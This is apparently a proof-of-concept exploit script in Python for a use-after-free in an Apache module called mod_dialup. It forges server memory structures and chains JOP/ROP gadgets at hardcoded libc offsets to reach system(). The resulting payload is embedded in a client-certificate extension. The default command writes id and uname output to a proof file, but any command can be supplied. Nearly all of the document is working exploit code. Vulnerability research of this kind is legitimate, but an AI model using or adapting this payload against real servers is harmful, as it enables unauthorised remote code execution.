#!/usr/bin/env python3
"""Cert payload for the mod_dialup UAF -> JOP/ROP -> system(cmd).

Tiling mode forges the freed baton with E (6-byte value, 8-byte slots):
  db->r = db->bb = E, and Q(E+8)=E+8 makes the brigade check DONE.
ap_finalize -> end_output_stream -> ap_pass_brigade(F, bb):
  rax = [F] = R; call [R+8] = JOP gadget
  JOP: push rax; pop rsp (rsp=R); rsi=R+0x48; rax=[F+8]=C2; jmp [C2+0x18]=ret
  ret -> [R]=add_rsp8_ret -> [R+0x10]=pop_rdi_ret -> rdi=[R+0x18]=cmd
      -> [R+0x20]=system -> [R+0x28]=exit
"""
import argparse
import os
import struct


LIBC = 0x7ffff7cdf000
SYSTEM = LIBC + 0x4c490
EXIT = LIBC + 0x3e680
ADD_RSP8_RET = LIBC + 0x278d3
RET = LIBC + 0x278d7
POP_RDI_RET = LIBC + 0x277e5
JOP = LIBC + 0x13a12c
MUTEX = 0x5555555f8410


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="0x5555557da7d4",
                    help="runtime address of the payload copy (image-specific)")
    ap.add_argument("--cmd", default="id > /rceproof/proof.txt 2>&1; "
                                     "uname -a >> /rceproof/proof.txt 2>&1")
    ap.add_argument("--outdir", default="/tmp/cert")
    args = ap.parse_args()
    E = int(args.base, 16)
    cmd = args.cmd.encode() + b"\0"
    marker = b"TILEPAYLOADMARKER0123456789ABCDEF"
    marker_off = 0x800

    cur = [0]
    def alloc(size, align=8):
        cur[0] = (cur[0] + align - 1) & ~(align - 1)
        off = cur[0]
        cur[0] += size
        return off

    req = alloc(0x2e0)
    pool = alloc(0x78)
    mp = alloc(0x28)
    ap_arena = alloc(0x200)
    bucket = alloc(0x20)
    nodes = [alloc(0xa0) for _ in range(2)]
    f = alloc(0x28)
    alloc(4, 1)                # align frec so R%16==0 -> system rsp%16==8
    r = alloc(0x38, 4)
    c2 = alloc(0x20)
    cmd_off = alloc(len(cmd), 1)
    marker_off_actual = max(marker_off, cur[0])
    total = marker_off_actual + len(marker)

    buf = bytearray(total)
    def wq(off, val):
        struct.pack_into("<Q", buf, off, val & 0xffffffffffffffff)
    def wd(off, val):
        struct.pack_into("<I", buf, off, val & 0xffffffff)

    # request_rec (E+0); connection self-pointer at E+8 for empty-brigade check
    wq(req + 0x00, E + pool)          # r->pool
    wq(req + 0x08, E + 8)             # r->connection = E+8
    wq(req + 0x10, 0)                 # r->server unused
    wq(req + 0x28, 0)                 # r->main = 0
    wd(req + 0x68, 0)                 # status OK
    wq(req + 0x88, E + bucket)        # conn->bucket_alloc (conn = E+8, +0x80)
    wd(req + 0xa8, 1)                 # conn->keepalive = AP_CONN_CLOSE
    wd(req + 0x17c, 0)                # eos_sent = 0
    wq(req + 0x1a8, E + f)            # output_filters
    wq(req + 0x1d0, MUTEX)            # invoke_mtx
    # fake pool P
    wq(pool + 0x30, 0)                # allocator NULL
    wq(pool + 0x58, E + mp)           # active
    wq(mp + 0x18, E + ap_arena)       # first_avail
    wq(mp + 0x20, E + ap_arena + 0x200)
    # fake bucket allocator (EOS create only; one node is enough)
    wq(bucket + 0x10, E + nodes[0])   # freelist
    for i, n in enumerate(nodes):
        wq(n + 0x00, 0xa0)
        wq(n + 0x08, E + bucket)
        wq(n + 0x10, 0)
        wq(n + 0x18, E + nodes[i + 1] if i + 1 < len(nodes) else 0)
    # fake filter F
    wq(f + 0x00, E + r)               # frec
    wq(f + 0x08, E + c2)              # ctx -> C2
    wq(f + 0x10, 0)                   # next
    wq(f + 0x18, 0)                   # r = NULL (skip EOS bookkeeping)
    wq(f + 0x20, 0)                   # c
    # frec + ROP chain
    wq(r + 0x00, ADD_RSP8_RET)        # popped after pivot
    wq(r + 0x08, JOP)                 # filter_func.out_func
    wq(r + 0x10, POP_RDI_RET)         # add rsp,8 -> here
    wq(r + 0x18, E + cmd_off)         # pop rdi -> cmd
    wq(r + 0x20, SYSTEM)              # ret -> system
    wq(r + 0x28, EXIT)                # system return -> exit
    # C2: [C2+0x18] = ret
    wq(c2 + 0x18, RET)
    buf[cmd_off:cmd_off + len(cmd)] = cmd
    buf[marker_off_actual:marker_off_actual + len(marker)] = marker

    os.makedirs(args.outdir, exist_ok=True)
    open(os.path.join(args.outdir, "payload.bin"), "wb").write(buf)
    n = len(buf)
    if n < 0x80:
        der = bytes([0x04, n])
    elif n < 0x100:
        der = bytes([0x04, 0x81, n])
    else:
        der = bytes([0x04, 0x82, (n >> 8) & 0xff, n & 0xff])
    der += buf
    ext = ("basicConstraints=CA:FALSE\n"
           "keyUsage=digitalSignature\n"
           "extendedKeyUsage=clientAuth\n"
           "1.3.6.1.4.1.99999.1 = DER:%s\n" % der.hex())
    open(os.path.join(args.outdir, "c4.ext"), "w").write(ext)
    open(os.path.join(args.outdir, "meta.txt"), "w").write(
        "base=%#x total=%#x marker_off=%#x\n" %
        (E, total, marker_off_actual))
    print("base=%#x total=%#x marker_off=%#x der=%d" %
          (E, total, marker_off_actual, len(der)))
    print("pool=%#x mp=%#x arena=%#x bucket=%#x nodes=%s f=%#x r=%#x "
          "c2=%#x cmd=%#x" %
          (pool, mp, ap_arena, bucket, [hex(x) for x in nodes], f, r, c2,
           cmd_off))
    print("system=%#x jop=%#x add8=%#x ret=%#x poprdi=%#x exit=%#x" %
          (SYSTEM, JOP, ADD_RSP8_RET, RET, POP_RDI_RET, EXIT))


if __name__ == "__main__":
    main()
